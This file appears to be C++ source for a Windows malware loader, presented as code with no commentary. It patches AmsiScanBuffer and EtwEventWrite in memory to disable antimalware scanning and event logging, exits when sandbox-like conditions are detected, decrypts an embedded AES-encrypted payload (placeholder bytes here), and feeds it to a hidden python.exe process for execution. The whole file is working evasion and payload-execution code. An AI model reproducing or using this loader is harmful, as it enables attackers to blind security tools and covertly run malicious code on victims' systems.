#include <windows.h>
#include <bcrypt.h>
#include <vector>
#include <string>

#pragma comment(lib, "bcrypt.lib")

void PatchAMSI() {
    HMODULE amsi = LoadLibraryA("amsi.dll");
    if (!amsi) return;
    PVOID target = GetProcAddress(amsi, "AmsiScanBuffer");
    if (!target) return;
    DWORD old;
    VirtualProtect(target, 6, PAGE_EXECUTE_READWRITE, &old);
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    memcpy(target, patch, sizeof(patch));
    VirtualProtect(target, 6, old, &old);
}

void PatchETW() {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    PVOID etw = GetProcAddress(ntdll, "EtwEventWrite");
    if (!etw) return;
    DWORD old;
    VirtualProtect(etw, 1, PAGE_EXECUTE_READWRITE, &old);
    BYTE patch[] = { 0xC3 };
    memcpy(etw, patch, 1);
    VirtualProtect(etw, 1, old, &old);
}

bool IsSandbox() {
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return true;
    
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    if (ms.ullTotalPhys < 2ULL * 1024 * 1024 * 1024) return true;
    
    if (GetTickCount64() < 5 * 60 * 1000) return true;
    
    return false;
}

extern "C" const unsigned char ENC_PAYLOAD[] = { 0x00 };
extern "C" const unsigned char AES_KEY[32] = { 0x00 };
extern "C" const unsigned char AES_IV[16] = { 0x00 };

std::vector<BYTE> DecryptPayload() {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCRYPT_KEY_HANDLE hKey = nullptr;
    std::vector<BYTE> out(sizeof(ENC_PAYLOAD));
    ULONG outLen = 0;

    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0);
    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CTR, sizeof(BCRYPT_CHAIN_MODE_CTR), 0);
    BCryptGenerateSymmetricKey(hAlg, &hKey, nullptr, 0, (PUCHAR)AES_KEY, sizeof(AES_KEY), 0);
    BCryptDecrypt(hKey, (PUCHAR)ENC_PAYLOAD, sizeof(ENC_PAYLOAD), (PUCHAR)AES_IV, sizeof(AES_IV), nullptr, out.data(), (ULONG)out.size(), &outLen, 0);

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    out.resize(outLen);
    return out;
}

void RunPayload(const std::vector<BYTE>& payload) {
    SECURITY_ATTRIBUTES sa = { sizeof(sa), nullptr, TRUE };
    HANDLE rd, wr;
    CreatePipe(&rd, &wr, &sa, 0);
    SetHandleInformation(rd, HANDLE_FLAG_INHERIT, HANDLE_FLAG_INHERIT);

    STARTUPINFOA si = { sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput = rd;
    si.hStdOutput = GetStdHandle(STD_OUTPUT_HANDLE);
    si.hStdError  = GetStdHandle(STD_ERROR_HANDLE);

    PROCESS_INFORMATION pi = {};
    char cmd[] = "python.exe -u -c \"import sys;exec(sys.stdin.read())\"";
    
    if (CreateProcessA(nullptr, cmd, nullptr, nullptr, TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        DWORD written;
        WriteFile(wr, payload.data(), (DWORD)payload.size(), &written, nullptr);
        CloseHandle(wr);
        WaitForSingleObject(pi.hProcess, 3000);
        TerminateProcess(pi.hProcess, 0);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    CloseHandle(rd);
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    if (IsSandbox()) {
        Sleep(30000);
        ExitProcess(0);
    }

    PatchAMSI();
    PatchETW();

    auto payload = DecryptPayload();
    if (payload.empty()) ExitProcess(1);

    RunPayload(payload);
    return 0;
}
